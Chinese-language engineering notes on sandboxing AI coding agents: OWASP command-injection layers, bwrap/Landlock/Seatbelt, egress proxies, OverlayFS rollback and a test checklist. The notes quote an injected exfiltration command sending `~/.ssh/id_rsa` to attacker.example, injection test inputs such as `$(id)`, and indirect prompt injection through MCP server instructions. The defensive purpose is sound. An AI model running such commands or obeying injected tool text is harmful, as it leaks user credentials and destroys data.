| **Firecracker MicroVM（或 Kata Containers / E2B 等控制面）** | 基于 KVM 硬件虚拟化为每个沙盒启动独立精简 Guest 内核 | 硬件级隔离，单沙盒内核漏洞不影响宿主机与其他租户 | 需要裸金属或支持 `/dev/kvm` 的嵌套虚拟化环境，需维护网络 TAP、根文件系统镜像、预热池与独立外部回收器 | 面向外部用户的多租户不可信 LLM 代码执行平台 |

### 5.4 OWASP OS Command Injection 防御分层

按 OWASP OS Command Injection Defense Cheat Sheet，防护优先级从高到低依次为：

1. **优先使用语言/平台原生 API**：例如在本地用 `Path.exists()` / `Path.is_dir()`，或通过容器 tar/文件 API 传输文件内容，而非拼 Shell 命令；
2. **必须执行外部命令时使用 `argv` 列表（`shell=False` / Docker `exec_create(cmd=[...])`）并配合 `--`**：彻底消除 Shell 词法解析与选项注入；
3. **仅在业务明确需要 Shell 语法（如执行用户提供的管道脚本）时使用 `shlex.quote()`**：同时明确 `shlex.quote()` 只防命令注入、不自动防选项注入，且不能以子串黑名单替代结构化隔离。

### 5.5 平台与环境边界

| 维度 | 本机 macOS（Docker Desktop） | 生产 Linux 宿主 / K8s 集群 |
| :--- | :--- | :--- |
| 容器内核与 cgroups | 运行在 Docker Desktop 管理的 Linux VM 内；宿主机临时目录经虚拟文件系统挂载，I/O 性能与权限映射与原生 Linux 有差异 | 直接运行在 Linux 宿主机内核，原生支持 cgroup v2、AppArmor/SELinux、seccomp 与 `RuntimeClass` |
| 非 root 用户与挂载目录权限 | 挂载宿主机临时目录进入容器时，需确保指定非 root UID/GID 对 `/workspace` 具备写权限，否则 `write_file` 会报 `PermissionError` | 同理需通过 `chown`、镜像内固定 UID 或 Kubernetes `fsGroup` 显式对齐工作目录所有权 |
| 容器内运行测试（如 `openmanus-dev`） | 单元测试通常使用 mock Docker API 验证配置参数与边界，集成测试才依赖可用 Docker daemon | 集成验证需严格控制测试容器泄漏清理，并给每个测试加独立超时与唯一名称前缀 |

### 5.6 延伸案例辨析：DuckDB 与 OS 执行沙盒的边界及架构启示

DuckDB（GitHub `duckdb/duckdb`，MIT 开源协议）是进程内嵌入式列式分析数据库（In-Process Embedded OLAP Engine）。业界常将其称为数据分析类 Agent 的“本地分析引擎/数据沙盒”，但在系统安全与架构层面必须严格区分**数据计算隔离**与**OS 级代码执行沙盒**：

- **明确边界（为何 DuckDB 本身不是安全执行沙盒）**：
  1. **继承宿主进程完整权限**：作为嵌入式 C++ 库运行于宿主 Python 进程地址空间内，共享宿主 UID、文件系统可见范围、环境变量与网络栈，且无内置多租户 RBAC/RLS 鉴权模型；
  2. **SQL 默认具备外部 I/O 与扩展加载能力**：可执行 `read_csv`、`COPY ... TO`、`ATTACH` 及扩展加载；即便组合启用 `enable_external_access = false`、`allow_community_extensions = false`、`autoinstall_known_extensions = false` 与 `lock_configuration = true`，官方仍明确将其界定为**应用内纵深防御**而非安全沙盒；
  3. **数据分析型 Agent 的标准三层纵深架构**：外环 **容器 / MicroVM 沙盒**（限制文件系统、网络、CPU/内存/PIDs）→ 中环 **SQL AST 静态校验与表/列白名单** → 内环 **Per-Session 独立 DuckDB 内存实例 + `lock_configuration` 加固**。
- **对 AI Agent 与后端工程的 6 条可迁移架构启示**：
  1. **计算下沉到进程本地（In-Process + Arrow 零拷贝）**：针对单会话、短生命周期、单机内存/磁盘可容纳的数据分析与产物处理，进程内计算配合 Apache Arrow 零拷贝可消除远程 RPC 序列化开销与额外网络故障面（衔接任务 06 本地大产物检索）；
  2. **列式存储 + 向量化执行 + 谓词/投影下推**：通过按列裁剪、适配 CPU Cache 的批量向量算子以及经 HTTP Range Request 只拉取远端 Parquet 命中块，避免全量加载。与任务 06/07 上下文工程同构——在数据源侧先做过滤聚合，只向昂贵计算层（CPU / LLM Context Window）送入最小必要观测；
  3. **用受限声明式 DSL 收敛 LLM 动作自由度**：相较于让模型直接生成图灵完备的 Python/Bash 代码，受限只读 SQL 既可做确定性 AST 静态校验，又由查询优化器自动兜底执行计划与 Out-of-Core 磁盘溢写。工具设计应优先提供收敛的结构化/声明式契约，仅在必要时才下放通用代码执行（衔接任务 02/04）；
  4. **单文件 / 瞬态内存便携状态与低成本 Per-Session 隔离**：支持 `:memory:` 与单文件 `.duckdb`（可 `read_only=True` 打开、直接文件快照、关闭即彻底释放、无后台守护进程），与任务 05 按会话独立资源归属及任务 13/15 Checkpoint 恢复同源；
  5. **诚实划定信任边界（组件内加固 $\neq$ 硬隔离边界）**：不把应用内开关、配置锁或黑名单（如 `terminal.py` 的 `_sanitize_command`）等同于操作系统安全沙盒，始终坚持外层硬隔离 + 中层确定性校验 + 内层最小权限的纵深防御；
  6. **零外部依赖的可移植内核设计（含编译至 `duckdb-wasm`）**：核心确定性引擎与重型外部基础设施解耦，既能跨语言嵌入或编译至 WebAssembly 线性内存沙盒，也启发 Agent Runtime 将校验、调度与策略核心从具体容器/云厂商 SDK 中抽离，保障本地高保真单测与生产平滑替换。
- **研究通用执行沙盒时的开源标杆分工**：若深入研究任务 05 对应的 OS/容器/虚拟化执行沙盒，应直接对照四个 Apache-2.0 开源项目——`opencontainers/runc`（标准 OCI 容器运行时）、`google/gvisor`（用户态应用内核拦截 syscall）、`firecracker-microvm/firecracker`（KVM 硬件虚拟化 MicroVM）与 `e2b-dev/e2b`（Agent 沙盒控制面与生命周期编排）。

### 5.7 轻量本地沙箱（`bwrap` / `Landlock` / `Seatbelt`）、受控出口代理与 OverlayFS 一键还原

> 参考整理：[NamiAI：Agent 沙箱设计与实现（01–08 系列）](https://namiai.tech/sandbox/)（结合 DeepSeek Harness `dsh-sandbox` / `dsh-sandbox-local` 工程设计）。

在单机 Docker 容器之外，现代 Coding Agent（如 DeepSeek Harness、Claude Code）广泛采用基于 OS 原生隔离原语的**轻量本地沙箱**与**受控出口代理**，其底层机制与容器完全同源，补齐了四项关键工程架构：

#### 1. 沙箱定位、控制面/执行面分离与 Fail-Closed 启动探针
- **实时边界优先于事后还原**：沙箱的核心职责是在命令执行当下阻断越界删除、密钥窃取与数据外泄，事后环境还原只是补充能力。
- **控制面与执行面分离**：Agent 主进程（负责联网调用 LLM、管理上下文与用户凭据）位于沙箱外部；真正放入沙箱隔离执行的，仅是不可控的终端命令、测试脚本与模型生成代码。这也解释了为何沙箱内部完全断网不会影响外层 Agent 正常调用大模型。
- **启动前真探针 + Fail-Closed（`SANDBOX_UNAVAILABLE`）与失败归因分流**：
  1. 禁止仅通过 `which bwrap` 等检查判断沙箱可用（二进制存在不代表当前容器/内核允许执行）；初始化必须真实运行一次只读空命令探针（Linux/macOS 执行 `true`，Windows 执行 `cmd /c exit 0`）。若全部候选后端探测失败，必须直接报错拒绝执行，严禁静默退化为无保护裸跑；
  2. 通过退出码区间与 `stderr` 致命特征规则（参考 DeepSeek Harness `RunnerFailureRule`）严格区分「沙箱运行器自身启动/权限故障」与「业务脚本正常非零退出」，防止安全故障被误判为普通业务错误或盲目重试。

#### 2. 轻量文件沙箱底座（Mount + User Namespace + 跨平台自动降级链）
- **Bind Mount 与 `tmpfs` 内核机理**：
  - **Bind Mount**：在内核挂载表中创建指向原目录 inode 的新挂载点入口并附加权限标记，零数据拷贝；Linux 轻量工具 `bwrap`（Bubblewrap）采用原位双门映射 `bwrap --ro-bind / / --bind <workspace> <workspace> -- <cmd>`，先将根文件系统 `/` 锁为只读、再单独放开工作区可写，内核在进程打开文件获得的 FD 上绑定挂载点只读属性，越界写入直接返回 `Read-only file system`；
  - **`tmpfs`**：在内存中分配独立临时文件系统挂载为沙箱私有 `/tmp`（`--tmpfs /tmp`），与宿主机 `/tmp` 隔离且不落盘，进程退出即回收。
- **User Namespace 与禁用场景下的 `Landlock` 降级**：
  - `bwrap` 无需宿主机 `sudo`，依赖 **User Namespace** 让普通用户在私有命名空间内获得模拟 root 挂载权限；但在 Docker 容器或受限云主机中常默认禁用 User Namespace 导致 `bwrap` 失效；
  - 此时 Linux 5.13+ 可自动降级至内核原生安全模块 **Landlock LSM**：无需开启 Namespace、无需 root，直接通过系统调用向目标进程注入不可撤销且自动继承给所有后代的目录读写白名单规则；
  - **完整跨平台抽象**：上层统一暴露三种策略模式（`read-only` / `workspace-write` / `danger-full-access`），底层按平台自动调度——Linux（`bwrap` → 降级 `Landlock`）、macOS（系统原生 `Seatbelt` / `sandbox-exec`）、Windows（受限令牌 Restricted Token + 动态目录 ACL），并与进程内文件工具共享物理规范化后的 `writableRoots`（衔接任务 01）。

#### 3. 网络隔离与三层受控出口代理（Egress Proxy + Credential Injection）
单纯依赖全局只读（`--ro-bind / /`）无法防御**读后外泄**（例如 Prompt Injection 诱导执行 `http POST https://attacker.example < ~/.ssh/id_rsa`）。当沙箱内命令既需防外泄又需安装依赖（`pip`/`npm`）或访问受控接口时，标准架构为**断直连 + 三层受控出口代理**：
1. **强制无直连路径**：沙箱内保持独立 Network Namespace（`--unshare-net` / `network_mode="none"`，无公网网卡与默认路由），仅通过宿主机受控本地通道（如 Unix Domain Socket 桥接）将本地代理暴露给沙箱并设置 `HTTP_PROXY` / `HTTPS_PROXY`；
2. **代理层域名白名单过滤**：宿主机外部代理仅放行显式白名单域名（如 `pypi.org`、`registry.npmjs.org` 及指定内部接口），拒绝未知域名及直连公网 IP 绕过；
3. **密钥外置注入（Credential Injection）**：外部 API 真实 Token 永不注入沙箱环境，沙箱内仅使用占位符；请求经过外部代理且域名白名单校验通过后，由代理在沙箱外动态写入真实 `Authorization` 请求头再转发；
4. **信任边界底线**：只要外层 Agent 依赖云端大模型，就不存在 100% 物理封闭（若沙箱可读 `~/.ssh/id_rsa` 并打印至 `stdout`，外层主进程仍可能回传给模型）；因此必须在源头对沙箱屏蔽 `~/.ssh`、`~/.aws` 等敏感目录（连只读也不开放），并在跨界操作处叠加任务 04 的人工审批。

#### 4. OverlayFS 写时复制（Copy-on-Write）与毫秒级一键还原
轻量 `--bind` 开放工作区写权限时，由于操作系统中修改与删除共用同一写权限，无法阻止失控脚本执行 `rm -rf ./*` 破坏当前工作区。Linux 内核原生挂载模式 **OverlayFS**（同时也是 Docker 镜像分层共享的底层机制）提供无需全量拷贝的一键还原能力：
- **四目录挂载模型**：`mount -t overlay overlay -o lowerdir=A,upperdir=B,workdir=W C`
  - `lowerdir`（`A`）：只读底层原件（支持多层叠加），运行期严格只读零变更；
  - `upperdir`（`B`）：唯一可写改动层，初始为空；
  - `workdir`（`W`）：供内核执行原子内部操作的空目录（须与 `upperdir` 位于同一文件系统）；
  - `merged`（`C`）：沙箱内可见的合并目录入口。
- **三类写操作内核行为**：① **新建文件**直接落入 `upperdir`；② **修改旧文件**触发写时复制（Copy-on-Write），内核先将 `lowerdir` 原件复制到 `upperdir` 再修改，`lowerdir` 保持不变；③ **删除旧文件**不触碰 `lowerdir`，仅在 `upperdir` 创建 **whiteout** 遮蔽标记使 `merged` 中不可见。
- **结算与取舍**：执行完毕 `umount C` 后，若失败则清空 `upperdir` 重新挂载即可毫秒级一键还原；若验收通过则由宿主机主程序将 `upperdir` 变更同步回 `lowerdir`。该机制同样适用于多 Sub-Agent 并发在同一大型代码库上独立试错（共享只读底座、各自独占可写层，衔接任务 14）。本地个人开发多采用 `--bind` + `git` 回滚，原因是 macOS/Windows 原生无 OverlayFS 且本地 IDE 通常需要实时看到文件变更。

#### 5. 沙箱能力四阶段渐进落地路线
1. **阶段 1（防逃逸与内存泄密）**：独立进程组两阶段强杀（`SIGTERM` → `SIGKILL`，组长先退不取消升级）+ 统一纯函数环境变量清洗（任务 03）；
2. **阶段 2（锁文件写入边界）**：跨平台轻量只读根 + 可写工作区（`bwrap` / `Landlock` / `Seatbelt` / Windows ACL）+ 物理路径规范化与单一事实来源 + Fail-Closed 启动探针（任务 01 + 05）；
3. **阶段 3（阻断网络外泄）**：默认断网（`--unshare-net` / `network_mode="none"`）+ 按需受控出口代理、域名白名单与密钥外置注入 + 屏蔽 `~/.ssh` 等高危目录（任务 05）；
4. **阶段 4（无痕还原与多租户上云）**：单机强还原采用 OverlayFS 或最小权限 Per-Session Docker 容器；公网多租户不可信代码执行演进至 gVisor 或 Firecracker MicroVM（衔接 5.3 与 7.2 节）。

## 六、四书主题阅读定位

下表为跨书主题定位，方便回查原书概念；具体章节号请以手头版本目录为准。

| 任务 05 模块 | 《深入理解 AI Agent》 | 《深入理解 AI Infra》 | DDIA | 《System Design Interview》 |
| :--- | :--- | :--- | :--- | :--- |
| MCP 超时与单节点隔离 | 外部工具接入与运行时容错主题 | 初始化阻塞对端到端延迟与可用性的影响 | 1e Ch 8 / 2e Ch 9：不可靠网络、进程停顿与部分失效 | 故障域隔离（Bulkhead）、超时预算与优雅降级 |
| 命名防冲突与 `instructions` 隔离 | 工具路由确定性、Indirect Prompt Injection 与信任分层 | 静态 System Prompt 前缀稳定性与 KV Cache 命中（衔接任务 07） | 元数据与契约边界清晰化主题 | 分布式命名空间隔离与确定性主键/哈希防碰撞 |
| Per-Session 容器隔离与最小权限 | 不可信执行环境与沙盒边界（衔接任务 01/03） | 多会话并发资源配额与单机资源争用隔离 | 共享可变状态引发的并发破坏与资源泄漏 | 多租户隔离、会话生命周期归属与容量上限 |
| 命令防注入与真实退出码 | 工具回执保真与上层重试/完成态验证（衔接任务 02/04/11） | 失败误判引发的无效多轮推理消耗 | 显式错误传播而非静默伪装成功 | 明确接口契约与可观测诊断信号 |

## 七、关键取舍、单机到分布式演进与项目映射

### 7.1 实践前应能说清的工程取舍

| 设计决策 | 简单方案 | 更强方案及必须承担的代价 |
| :--- | :--- | :--- |
| 多 MCP Server 初始化 | 串行遍历 + 单节点超时 | 有界并发初始化（如 `asyncio.gather(..., return_exceptions=True)` + 单节点超时）：显著缩短多 Server 冷启动时间，但需更仔细处理每个 Server 的独立任务归属与 AnyIO cancel scope 清理 |
| 工具命名冲突处理 | 发现冲突直接显式报错拒绝注册 | 规范化后追加确定性短哈希后缀并保持长度 `<= 64`：兼容多 Server 暴露同名工具，但模型看到的工具名可读性略降，且仍需保证 `disconnect()` 准确按归属移除 |
| 沙盒复用粒度 | 每次工具调用新建并销毁容器 | 按会话（Per-Session）独立容器：保留会话内文件与安装依赖、大幅减少容器冷启动开销，但需实现会话级 `finally` 清理与空闲超时回收 |
| 沙盒命令执行方式 | 统一复用单个交互式 PTY Bash | 探测/文件操作走无状态 `exec_run(argv, tty=False, demux=True)`，仅在明确需要交互 Shell 语义时提供独立会话：彻底根除命令注入与退出码丢失，但需明确工作目录与环境变量传递方式 |
| 容器非 root 权限配置 | 保持默认镜像 `root` 但仅限制 CPU/内存 | 显式配置非 root `user` + `cap_drop=["ALL"]` + `no-new-privileges:true` + `pids_limit`：显著缩小逃逸与提权面，但需在镜像或创建流程中显式处理 `/workspace` 挂载目录写权限 |

### 7.2 单机实现 → 多实例无状态生产集群替换方案

针对 AI 应用开发 / Agent 后端工程岗的系统设计追问，需能把任务 05 的单机实现平滑翻译为生产多实例方案：

| 维度 | OpenManus 任务 05（单机原型） | 生产多实例无状态集群（Agent 后端面试延伸） |
| :--- | :--- | :--- |
| **MCP 连接管理** | 业务进程内直接维护多个 `stdio` / `sse` 会话与退出栈 | 拆出独立 **MCP Gateway** 服务：使用 Streamable HTTP 替代业务 Pod 内拉起 `stdio` 子进程，集中管理每租户 OAuth 2.1 凭证、连接池、单节点熔断器与工具 Schema 摘要校验 |
| **沙盒生命周期与隔离** | 进程内 Per-Session `DockerSandbox` 绑定到单 Agent 实例 | 拆出独立 **Sandbox Pool / Orchestrator**（基于 K8s + gVisor 或 Firecracker）：维护预热池降低冷启动延迟，通过 `session_id` 做亲和路由；引入独立外部 TTL Reaper 清理因业务 Pod 崩溃遗留的孤儿沙盒 |
| **工作区与大产物存储** | 宿主机临时目录绑定挂载到容器 `/workspace` | 会话态代码与文件通过对象存储（OSS/S3）或按会话挂载的持久化卷同步，容器销毁后按保留策略回收，避免宿主机本地磁盘被多租户临时目录写满 |
| **故障观测与告警** | 本地日志记录超时 `server_id`、退出码与清理异常 | 将 MCP 初始化耗时、降级率、沙盒创建耗时、OOM/PID 超限事件与命令非零退出率统一接入 Prometheus/Trace 体系（衔接任务 16） |

### 7.3 简历项目映射与事实边界

以下映射严格区分项目已有事实与理论延展，不新增未经核实的线上指标或已落地组件：

* **千岛卖家助手**：简历已有将卖家配置、商品及订单查询封装为 MCP/业务工具，并严格区分数据查询与敏感写操作的实践。任务 05 对应的直接工程问题是：接入多个远程 MCP/业务工具服务时，如何防止单个下游超时阻塞整个 Agent 初始化、如何防止多服务工具重名覆盖，以及如何防止外部返回文本污染高权限提示词。这属于理论与架构映射，不代表卖家助手部署了本地 Docker 代码沙盒。
* **千岛智能客服**：在周均 5 万会话的并发架构下，任务 05 的 Per-Session 隔离原则直接对应“多并发会话之间严禁共享可变执行环境或互相销毁资源”；同时外部工具返回与元数据的非 `system` 隔离原则，与千岛 V2 的上下文治理和前缀缓存稳定性直接衔接。
* **BubbleSkills**：可在 L1 确定性静态校验阶段提前拦截重名工具/技能、越界路径声明和危险指令模式；但静态校验仅作用于发布与加载前，无法替代任务 05 在运行时的容器最小权限基线、无 Shell 参数传递和单节点超时隔离。

## 八、验收检查清单：用什么证据证明完成

以下为后续动手实现时的验收方向，本轮未执行代码修改或测试运行。建议单元测试通过隔离 mock 验证所有边界，并在可用 Docker 环境中补充受控集成用例。

| 验收目标 | 应保留的证据 | 不足以证明完成的现象 |
| :--- | :--- | :--- |
| MCP 单节点超时与隔离 | 模拟 1 个阻塞超时 Server + 1 个健康 Server：初始化在有界时间内返回，超时 Server 记录明确诊断信息且其半初始化 `exit_stack`/连接已关闭，健康 Server 工具与本地工具正常执行 | 仅测试全部 Server 正常启动，或只验证捕获了连接拒绝异常而未测试挂起超时 |
| 跨 Task 清理安全 | 触发单 Server 超时、断开单个 Server 以及 `disconnect()` 全部关闭时，不触发未处理的 AnyIO `cancel scope` 崩溃，且无残留子进程/连接 | 靠宽泛捕获隐藏清理失败而未确认资源释放 |
| MCP 工具名防冲突 | 构造两个规范化或 64 字符截断后同名的 MCP 工具，以及与本地工具同名的 MCP 工具：验证不会静默覆盖（唯一确定性命名或显式报错），且断开某一 Server 时不影响另一 Server 或本地工具 | 仅检查两个完全不同的短名称同时存在 |
| 远程 `instructions` 信任隔离 | 检查连接带 `instructions` 的 MCP Server 后生成的对话消息列表：该内容绝不以 `role="system"` 出现，且包含明确来源标识与边界包装；系统前缀保持稳定 | 仅靠肉眼判断模型“没有听恶意指令” |
| Per-Session 沙盒隔离 | 并发运行会话 A 与会话 B，让会话 A 提前结束（含正常结束与抛异常结束）：确认两会话使用不同沙盒实例/容器，会话 A 清理后会话 B 读写文件与执行命令均正常，且会话 A 对应的宿主机临时目录被清理 | 串行跑完会话 A 再跑会话 B，或未验证并发交叠清理 |
| 容器最小权限与资源基线 | 校验传递给 Docker `create_host_config` / `create_container` / `exec_create` 的配置：`pids_limit` 显式大于 0、`privileged` 为 `False`、剥离不必要 Capabilities（`cap_drop=["ALL"]`）、配置 `no-new-privileges:true`、非默认高权限用户、默认 `network_mode="none"` 且挂载模式受控 | 只配置了 `mem_limit` 与 `cpu_quota`，忽略 `terminal.py` 中的 `privileged=True, user="root"` |
| 沙盒路径与命令防注入 | 对 `exists`、`is_directory`、`write_file`、`copy_to`、`_view_directory` 传入包含空格、单双引号、`; touch /tmp/injected`、`$(id)` 及 `-e` 开头的路径名：确认未产生任何副作用文件且正常带空格文件名可正确识别 | 仅靠黑名单字符串匹配拦截 `rm -rf /` |
| 真实退出码与 `stderr` 语义 | 执行成功命令（含纯数字输出如 `echo 42`）、不存在命令（如退出码 127）、显式失败命令（如 `sh -c "echo err >&2; exit 3"`）：确认返回真实 `exit_code`、完整保留纯数字 `stdout` 且 `stderr` 非空独立返回 | 失败命令仍返回 `(0, ..., "")`，或纯数字输出被误过滤为空 |

## 九、自检与面试追问

1. 为什么在 Python MCP SDK 中，用 `asyncio.wait_for()` 包裹 `exit_stack.enter_async_context(...)` 容易在后续 `disconnect()` 时触发 AnyIO 的 `cancel scope` 异常？`asyncio.timeout()` 与独立 Owner Task 分别解决了哪一层问题？
2. 当一个 MCP Server 在 `enter_async_context(stdio_client(...))` 成功后、在 `session.initialize()` 阶段超时失败，如果外层只记录日志而未关闭 `exit_stack`，系统会留下什么资源后果？
3. `_sanitize_tool_name()` 把非法字符折叠为 `_` 并直接截断到 64 字符，在什么具体输入下会导致静默覆盖？如果改为确定性哈希后缀，如何保证既不超过 64 字符、又不影响 `disconnect(server_id)` 的精确清理？
4. 为什么把远端 MCP 返回的 `instructions` 封装为 `Message.system_message(...)` 会同时破坏安全信任边界与推理层前缀缓存？把角色降级并加边界分隔符后，为什么仍不能宣称彻底杜绝间接提示词注入？
5. 为什么任务 03 的 POSIX 进程组隔离不足以替代任务 05 的容器隔离？容器中的 PID Namespace、`pids_limit`、`cap_drop=["ALL"]` 与 `no-new-privileges` 分别拦截什么攻击面？
6. OpenManus 当前代码中，`BaseAgent.run()` 与全局 `SANDBOX_CLIENT` 单例在双会话并发场景下会按什么精确时序触发串清理故障？如果复用仓库已有的 `SandboxManager`，还需要注意哪两个工程边界？
7. 为什么 `terminal.py` 中 `exec_create(..., privileged=True, user="root")` 会让容器创建阶段做的多项最小权限基线实际失效？如果改为非 root 用户运行，宿主机挂载到 `/workspace` 的临时目录可能遇到什么权限报错？
8. 为什么仅用 `shlex.quote(path)` 拼接 `f"mkdir -p {quoted}"` 仍不能防御所有路径参数攻击？传入 `["mkdir", "-p", "--", path]` 与 `["test", "-e", path]` 给非交互 `exec_create` 为什么能同时防御命令注入与选项注入（以及为何 `test` 不能加 `--`）？
9. 在 Docker Engine API 中，为什么 `tty=True` 会使 `exec_start(..., demux=True)` 无法分离 `stderr`？`SandboxFileOperator.run_command()` 硬编码返回退出码 `0` 会如何传导并破坏任务 02、04 和 11 的运行逻辑？
10. 如果把任务 05 迁移到多实例无状态生产集群（例如支撑周均 5 万会话的后端服务），你会如何拆分 MCP 接入层与沙盒执行层，并在标准容器、gVisor 与 Firecracker 之间做选型权衡？

## 十、官方参考资料

查阅日期：2026-12-25。官方规范与文档用于确立机制与设计边界，不代替本机或生产环境的实测验收。

| 来源 | 用途 |
| :--- | :--- |
| [MCP Specification](https://modelcontextprotocol.io/specification) | MCP 协议架构、传输层演进（stdio / Streamable HTTP）、工具与安全信任边界 |
| [AnyIO：Cancellation and Scopes](https://anyio.readthedocs.io/en/stable/cancellation.html) | AnyIO Cancel Scope 同 Task 退出约束与结构化并发取消语义 |
| [Python 3.12：asyncio Tasks and Timeouts](https://docs.python.org/3.12/library/asyncio-task.html) | `asyncio.timeout`（同 Task）与 `asyncio.wait_for`（子 Task）行为差异 |
| [Python 3.12：contextlib.AsyncExitStack](https://docs.python.org/3.12/library/contextlib.html) | 异步上下文栈 LIFO 清理契约与异常路径资源回收 |
| [Python 3.12：shlex.quote](https://docs.python.org/3.12/library/shlex.html) | POSIX Shell 字符串安全转义及其与选项注入的边界 |
| [Docker SDK for Python：Low-Level API](https://docker-py.readthedocs.io/en/stable/api.html) | `create_host_config` 安全与资源参数、`exec_create`、`exec_start(demux=True)` 与 `exec_inspect` |
| [Docker Engine Security](https://docs.docker.com/engine/security/) | 容器内核隔离边界、非 root、Capabilities 与 Docker Daemon Socket 风险 |
| [Docker：Runtime options with Memory, CPUs, and GPUs](https://docs.docker.com/engine/containers/resource_constraints/) | cgroup 内存、CPU 与 `pids_limit` 资源约束配置 |
| [Linux：capabilities(7)](https://man7.org/linux/man-pages/man7/capabilities.7.html) | Linux 特权拆分与 `cap_drop` 最小权限原理 |
| [Linux：execve(2)](https://man7.org/linux/man-pages/man2/execve.2.html) | 无 Shell 参数数组直接执行系统调用机制 |
| [OWASP：OS Command Injection Defense Cheat Sheet](https://cheatsheetseries.owasp.org/cheatsheets/OS_Command_Injection_Defense_Cheat_Sheet.html) | 命令注入与选项注入防护分层原则 |
| [Kubernetes：Pod Security Standards](https://kubernetes.io/docs/concepts/security/pod-security-standards/) | 生产容器 Restricted 安全基线与共享内核局限 |
| [gVisor Documentation](https://gvisor.dev/docs/) | 用户态应用内核隔离机制与系统调用开销权衡 |
| [Firecracker MicroVM](https://firecracker-microvm.github.io/) | KVM 硬件虚拟化微虚拟机强隔离与运维前提 |
| [NamiAI：Agent 沙箱设计与实现（01–08 系列）](https://namiai.tech/sandbox/) | DeepSeek Harness 沙箱实践拆解：Fail-Closed 探针、`bwrap`/`Landlock`/`Seatbelt` 降级链、受控出口代理与密钥外置注入、OverlayFS 一键还原 |

## 我的笔记与踩坑记录

-
